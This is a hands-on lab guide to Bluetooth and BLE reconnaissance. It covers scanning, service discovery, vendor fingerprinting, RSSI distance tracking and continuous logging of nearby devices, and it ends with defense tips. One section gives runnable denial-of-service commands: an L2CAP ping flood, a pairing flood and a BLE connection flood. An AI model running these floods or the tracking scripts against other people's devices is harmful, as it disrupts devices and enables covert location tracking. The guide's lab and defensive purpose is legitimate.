# Bluetooth Recon & Attacks — Local Lab

## Overview

Bluetooth has a 30-100m range (BT Classic) and exposes device name, class, services, and MAC address. BLE (Bluetooth Low Energy) devices continuously broadcast advertisements. This lab covers scanning, enumeration, service discovery, and basic attacks against your own devices.

**WARNING: Only scan your own devices. Scanning others without consent is illegal in most jurisdictions.**

---

## 1. Check Bluetooth Hardware

```bash
# List adapters and their status
hciconfig -a

# Or with bluetoothctl
bluetoothctl show

# Bring the adapter up if down
sudo hciconfig hci0 up

# Check if blocked by rfkill (hardware/software kill switch)
rfkill list
sudo rfkill unblock bluetooth
```

### Install tools

```bash
sudo apt install -y bluez bluez-tools bluetooth rfkill
sudo apt install -y libbluetooth-dev pkg-config
pip install bleak pybluez
```

---

## 2. Scanning for Discoverable Devices

### Quick scan (shows name and MAC)

```bash
hcitool scan
```

### Inquiry scan (shows class and clock offset)

```bash
hcitool inq
# Returns: MAC  clock_offset  class
# Class encodes device type (0x200404 = smartphone, 0x000408 = headset)
```

### Interactive scan with bluetoothctl

```bash
bluetoothctl <<'EOF'
power on
scan on
# Wait 10-15 seconds for devices to appear
devices
scan off
exit
EOF
```

### Continuous monitoring over time

```bash
#!/bin/bash
# Log all Bluetooth devices seen over time
echo "=== Bluetooth Discovery Log ===" >> bt-log.txt
while true; do
    TS=$(date '+%Y-%m-%d %H:%M:%S')
    DEV=$(hcitool scan 2>/dev/null | tail -n +2)
    if [ -n "$DEV" ]; then
        echo "[$TS]" >> bt-log.txt
        echo "$DEV" >> bt-log.txt
        echo "[$TS] Found: $(echo "$DEV" | wc -l) devices"
    fi
    sleep 30
done
```

### Verify scan works

```bash
# Put your phone in discoverable mode first (Android: Settings → Bluetooth → Visible)
# Then run hcitool scan — it should appear
```

---

## 3. Service Discovery (SDP)

### Browse all services on a device

```bash
sdptool browse AA:BB:CC:DD:EE:FF
```

Output shows every Bluetooth profile supported:
- **A2DP** — Advanced Audio Distribution (stereo audio)
- **HFP / HSP** — Hands-Free / Headset Profile
- **OPP / FTP** — Object Push / File Transfer
- **HID** — Human Interface Device (keyboard, mouse)
- **SPP** — Serial Port Profile
- **PAN** — Personal Area Networking (tethering)
- **PBAP** — Phone Book Access
- **MAP** — Message Access Profile
- **GATT** — Generic Attribute Profile (for BLE services)

### Search for a specific service

```bash
sdptool search --bdaddr AA:BB:CC:DD:EE:FF SP
# Or search all records
sdptool records AA:BB:CC:DD:EE:FF
```

### Check if device is discoverable and reachable

```bash
# Dedicated discovery — more thorough
sudo hcitool dc AA:BB:CC:DD:EE:FF 2>/dev/null
hcitool cc AA:BB:CC:DD:EE:FF
# If no error, device is reachable
```

---

## 4. Bluetooth Low Energy (BLE) Recon

Modern devices (phones, fitness trackers, smart home) use BLE continuously.

### BLE scan with hcitool

```bash
# Basic BLE scan (Ctrl+C to stop)
sudo hcitool lescan

# Show duplicates (most devices advertise repeatedly)
sudo hcitool lescan --duplicates
```

### Detailed BLE scanning with bleak (Python)

```python
#!/usr/bin/env python3
import asyncio
from bleak import BleakScanner

async def scan():
    print("Scanning BLE devices (10 seconds)...")
    devices = await BleakScanner.discover(timeout=10, return_adv=True)
    for addr, (device, adv_data) in devices.items():
        print(f"Name: {device.name or 'N/A'}")
        print(f"  Address: {device.address}")
        print(f"  RSSI: {device.rssi} dBm")
        print(f"  Metadata: {device.metadata}")
        print(f"  Adv data: {adv_data}")
        print("---")

asyncio.run(scan())
```

Save as `ble_scan.py`, run: `python3 ble_scan.py`

### Monitor raw BLE advertisement packets

```bash
# btmon shows raw HCI traffic
sudo btmon &
BTPID=$!
sudo hcitool lescan --duplicates 2>/dev/null &
LESPID=$!
sleep 5
sudo kill $LESPID $BTPID 2>/dev/null
```

---

## 5. Device Fingerprinting

### Identify vendor by MAC (OUI lookup)

```bash
# First 3 bytes (6 hex chars) = Organizationally Unique Identifier (OUI)
OUI=$(echo "AA:BB:CC:DD:EE:FF" | cut -d: -f1-3 | tr -d ':')

# Look up vendor
curl -s "https://api.macvendors.com/$OUI"

# Or use local OUI database
# /var/lib/misc/oui.txt (if installed) or
grep -i "$OUI" /usr/share/ieee-data/oui.txt 2>/dev/null | head -1
```

### Device class reference

From `hcitool inq` output, the class field encodes device type:

| Class (hex) | Device type |
|---|---|
| `0x200404` | Smartphone |
| `0x200408` | Smartphone (alternate) |
| `0x000104` | Desktop computer |
| `0x00010c` | Laptop |
| `0x000408` | Headset |
| `0x000500` | Keyboard |
| `0x000540` | Mouse |
| `0x000580` | Keyboard + Mouse combo |
| `0x100214` | Car hands-free |
| `0x080104` | Tablet |
| `0x000418` | Speakers |

---

## 6. RSSI Tracking — Distance Estimation

```bash
#!/bin/bash
# Track signal strength over time to gauge distance
DEVICE="$1"
if [ -z "$DEVICE" ]; then
    echo "Usage: $0 <MAC>"
    exit 1
fi

echo "Tracking RSSI for $DEVICE (Ctrl+C to stop)"
while true; do
    RSSI=$(hcitool rssi "$DEVICE" 2>/dev/null | grep -oP '\-?\d+')
    if [ -n "$RSSI" ]; then
        echo "$(date +%s) $RSSI dBm"
        # RSSI -30 = very close, -50 = nearby, -70 = mid-range, -90 = edge of range
    else
        echo "$(date +%s) out of range"
    fi
    sleep 1
done | tee rssi-log.txt
```

Walk around with your phone and watch RSSI go up (closer) and down (farther).

---

## 7. Bluetooth Attacks (on your own devices)

### L2CAP ping flood (potential DoS on older stacks)

```bash
sudo l2ping -f -s 600 AA:BB:CC:DD:EE:FF
# -f = flood, -s = packet size (max 65535)
# Can crash older/unpatched Bluetooth stacks
```

### Pairing request flood

```bash
while true; do
    bluetoothctl pair AA:BB:CC:DD:EE:FF 2>/dev/null
    sleep 1
done
```

### BLE connection flood (de-authenticate legitimate connections)

```python
#!/usr/bin/env python3
import asyncio
from bleak import BleakClient

async def flood_ble(addr):
    for _ in range(20):
        try:
            async with BleakClient(addr, timeout=3) as c:
                await c.disconnect()
        except Exception:
            pass

asyncio.run(flood_ble("AA:BB:CC:DD:EE:FF"))
```

---

## 8. Extract Bluetooth Data from Android (via ADB)

```bash
# Enable USB debugging on Android first

# Get phone's Bluetooth MAC
adb shell settings get secure bluetooth_address

# List paired devices
adb shell content query --uri content://settings/secure \
  --where "name='bluetooth_devices'"

# Dump complete Bluetooth manager state
adb shell dumpsys bluetooth_manager | head -100

# List bonded devices
adb shell dumpsys bluetooth_manager | grep -A 5 "Bonded"
```

---

## 9. Full Recon Script

```bash
#!/bin/bash
# Bluetooth recon on a specific device

DEVICE="$1"
if [ -z "$DEVICE" ]; then
    echo "Usage: $0 <MAC address>"
    hcitool scan
    exit 1
fi

echo "=== Bluetooth Recon: $DEVICE ==="

# Vendor
OUI=$(echo "$DEVICE" | tr -d ':' | head -c 6)
echo -n "Vendor: "
curl -sf "https://api.macvendors.com/$OUI" || echo "Unknown"

# Device name
echo -n "Name: "
hcitool name "$DEVICE" 2>/dev/null || echo "Unknown"

# RSSI (distance estimate)
echo -n "RSSI: "
hcitool rssi "$DEVICE" 2>/dev/null || echo "N/A"

# Device class
echo "Class info:"
hcitool inq 2>/dev/null | grep -i "$(echo $DEVICE | tr 'A-Z' 'a-z')" || echo "  Not in inquiry"

# Services
echo "Services (first 20 lines):"
timeout 5 sdptool browse "$DEVICE" 2>/dev/null | \
    grep -E "(Service Name|Service RecHandle|Protocol Descriptor|Channel)" | head -20

echo ""
echo "=== Recon complete ==="
```

---

## Tools Summary

| Tool | Purpose |
|---|---|
| `hcitool` | BT scanning, inquiry, name, RSSI |
| `sdptool` | Service Discovery Protocol (SDP) browsing |
| `bluetoothctl` | Interactive device control, pairing, scanning |
| `btmon` | Raw HCI packet monitoring |
| `bleak` | Python BLE library — scan, connect, enumerate |
| `pybluez` | Python Bluetooth library — RFCOMM, L2CAP |
| `l2ping` | L2CAP echo request (ping, DoS) |
| `adb` | Extract Bluetooth data from Android |
| `rfkill` | Hardware/software radio kill switch control |

---

## Defense Notes

- **Turn Bluetooth off** when not in use — only bulletproof defense
- **Disable discoverable mode** — makes you invisible to `hcitool scan` (but paired devices still see you)
- **Never pair with unknown devices in public** — especially devices requesting pairing
- **Forget old pairings** beyond trusted devices
- **Bluetooth 5.0+** uses LE Secure Connections (stronger pairing, ECDH key exchange)
- **BLE devices** broadcast even when not connected — they advertise continuously
- **Check what services your own devices expose** — you'll often find more than expected
